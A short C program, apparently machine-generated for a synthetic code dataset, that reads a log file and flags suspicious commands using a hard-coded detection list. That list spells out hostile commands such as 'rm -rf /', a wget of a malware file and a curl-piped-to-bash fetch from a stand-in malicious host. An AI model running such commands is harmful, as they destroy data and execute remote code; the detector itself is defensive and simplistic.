//MISTRAL-7B DATASET v1.0 Category: Intrusion detection system ; Style: Sherlock Holmes
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdbool.h>

#define MAX_LINE_LENGTH 1024
#define MAX_NUM_LOGS 1000

struct LogEntry {
    char timestamp[20];
    char username[20];
    char command[100];
};

bool isSuspicious(const char *command) {
    // List of known suspicious commands
    const char *suspiciousCommands[] = {
        "rm -rf /",
        "chmod 777 /",
        "wget http://malicious.site/malware.exe",
        "bash <(curl -s https://malicious.site/command.sh)",
        "sudo bash -c 'echo I am root > /root/message.txt'"
    };

    size_t numSuspiciousCommands = sizeof(suspiciousCommands) / sizeof(suspiciousCommands[0]);
    for (size_t i = 0; i < numSuspiciousCommands; ++i) {
        if (strstr(command, suspiciousCommands[i]) != NULL) {
            return true;
        }
    }

    return false;
}

int main() {
    FILE *logFile;
    struct LogEntry logs[MAX_NUM_LOGS];
    size_t numLogs = 0;

    logFile = fopen("system.log", "r");
    if (logFile == NULL) {
        fprintf(stderr, "Error: Unable to open log file.\n");
        return 1;
    }

    while (fgets(logs[numLogs].timestamp, sizeof(logs[numLogs].timestamp), logFile) != NULL) {
        fgets(logs[numLogs].username, sizeof(logs[numLogs].username), logFile);
        fgets(logs[numLogs].command, sizeof(logs[numLogs].command), logFile);

        // Remove newline characters from the command string
        size_t len = strlen(logs[numLogs].command);
        if (len > 0 && logs[numLogs].command[len - 1] == '\n') {
            logs[numLogs].command[len - 1] = '\0';
        }

        ++numLogs;

        if (numLogs >= MAX_NUM_LOGS) {
            fprintf(stderr, "Warning: Reached maximum number of logs.\n");
            break;
        }
    }

    fclose(logFile);

    printf("=========================\n");
    printf("Sherlock's Log Analyzer\n");
    printf("=========================\n\n");

    for (size_t i = 0; i < numLogs; ++i) {
        printf("[%s] %s -> %s\n", logs[i].timestamp, logs[i].username, logs[i].command);

        if (isSuspicious(logs[i].command)) {
            printf("Suspicious activity detected: %s\n", logs[i].command);
        }
    }

    return 0;
}